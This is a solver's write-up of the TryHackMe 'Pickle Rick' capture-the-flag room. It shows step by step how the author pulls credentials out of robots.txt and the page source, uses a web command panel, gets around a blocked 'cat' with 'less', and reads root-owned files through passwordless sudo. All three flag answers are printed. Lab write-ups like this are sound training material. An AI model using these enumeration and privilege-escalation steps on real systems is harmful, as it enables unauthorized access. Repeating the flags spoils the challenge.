# Pickle Rick — TryHackMe Writeup

**Challenge:** Pickle Rick  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/picklerick](https://tryhackme.com/room/picklerick)  
**Target OS:** Linux (Ubuntu)  
**Solver:** zham

**Flags:**
- Ingredient 1: `mr. meeseek hair`
- Ingredient 2: `1 jerry tear`
- Ingredient 3: `fleeb juice`

---

## Description

"A Rick and Morty CTF. Help turn Rick back into a human!"

A web challenge where you exploit a web server to find three secret ingredients to finish Rick's pickle-reverse potion. Requires basic web enumeration and command execution through a web portal.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `curl`, `firefox`, `nc`

---

## Step 1: Connect to TryHackMe VPN

```bash
sudo openvpn /media/sf_downloads/ap-south-1-mimikatzhi-regular.ovpn
```

Wait until you see:
```
Initialization Sequence Completed
```

Keep this terminal open. Open a new terminal for the next steps.

---

## Step 2: Verify Connectivity

```bash
ping -c 3 10.49.186.42
```

**Result:**
```
3 packets transmitted, 3 received, 0% packet loss
```

✅ Machine is reachable.

---

## Step 3: Enumerate the Web App

Open the web app in Firefox:

```bash
firefox http://10.49.186.42 &
```

The page shows a "Help Morty!" message — Rick turned himself into a pickle and forgot his password. No obvious credentials on the page.

Check `robots.txt` for hidden info:

```bash
curl http://10.49.186.42/robots.txt
```

**Result:**
```
Wubbalubbadubdub
```

✅ **Password found: `Wubbalubbadubdub`**

Check the page source for the username:

```bash
curl http://10.49.186.42 | grep -i "user\|login\|pass\|name"
```

**Result:**
```
Note to self, remember username!
Username: R1ckRul3s
```

✅ **Username found: `R1ckRul3s`**

---

## Step 4: Login to the Portal

Navigate to the login page:

```bash
firefox http://10.49.186.42/login.php &
```

Enter the credentials:
- **Username:** `R1ckRul3s`
- **Password:** `Wubbalubbadubdub`

Click **Login**.

**Result:** Redirected to `portal.php` — a **Command Panel** where you can execute Linux commands.

---

## Step 5: Find Ingredient 1

List the current directory in the Command Panel:

```
ls
```

**Result:**
```
Sup3rS3cretPickl3Ingred.txt
assets
clue.txt
denied.php
index.html
login.php
portal.php
robots.txt
```

Read the ingredient file. `cat` is disabled, so use `less`:

```
less Sup3rS3cretPickl3Ingred.txt
```

**Result:**
```
mr. meeseek hair
```

✅ **Ingredient 1: `mr. meeseek hair`**

---

## Step 6: Find Ingredient 2

Check Rick's home directory:

```
ls /home/rick
```

**Result:**
```
second ingredients
```

Read the file (filename has a space, use quotes):

```
less /home/rick/"second ingredients"
```

**Result:**
```
1 jerry tear
```

✅ **Ingredient 2: `1 jerry tear`**

---

## Step 7: Find Ingredient 3

Check the root directory using sudo (the web user has sudo privileges):

```
sudo ls /root
```

**Result:**
```
3rd.txt
snap
```

Read the file:

```
sudo less /root/3rd.txt
```

**Result:**
```
3rd ingredients: fleeb juice
```

✅ **Ingredient 3: `fleeb juice`**

---

## Mistakes Made

### ❌ Typed the password with a leading space
When logging in, accidentally typed ` R1ckRul3s` with a space before the username, which caused "Invalid username or password". Always make sure there is no extra whitespace.

### ❌ Used `cat` to read files
`cat` is disabled on this server and returns "Command disabled to make it hard for future PICKLEEEE RICCCKKKK". Use `less` instead.

### ❌ VPN not connected before trying to reach the machine
Without VPN, `ping` shows 100% packet loss and Firefox shows "Unable to connect". Always verify VPN is connected first with `ip a | grep tun`.

---

## All Flags Summary

| Ingredient | Location | Value |
|------------|----------|-------|
| Ingredient 1 | `Sup3rS3cretPickl3Ingred.txt` (web root) | `mr. meeseek hair` |
| Ingredient 2 | `/home/rick/second ingredients` | `1 jerry tear` |
| Ingredient 3 | `/root/3rd.txt` | `fleeb juice` |

---

## Attack Chain Summary

```
curl robots.txt → password: Wubbalubbadubdub
   ↓
curl page source → username: R1ckRul3s
   ↓
Login to portal.php → Command Panel
   ↓
ls → Sup3rS3cretPickl3Ingred.txt → less → Ingredient 1
   ↓
ls /home/rick → "second ingredients" → less → Ingredient 2
   ↓
sudo ls /root → 3rd.txt → sudo less → Ingredient 3
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | Enumerate web pages and read source |
| `firefox` | Browse the web app and login portal |
| `openvpn` | Connect to TryHackMe VPN |

---

## Key Takeaways

1. **Always check `robots.txt`** — it often contains passwords, hints, or hidden paths
2. **Always read the HTML source** — usernames and credentials are often hidden in comments or meta tags
3. **`cat` may be blocked** — use `less`, `more`, or `grep` as alternatives to read files
4. **Check sudo privileges** — `sudo ls /root` worked without a password, giving direct access to root files
5. **Filenames can have spaces** — always wrap them in quotes: `less /home/rick/"second ingredients"`
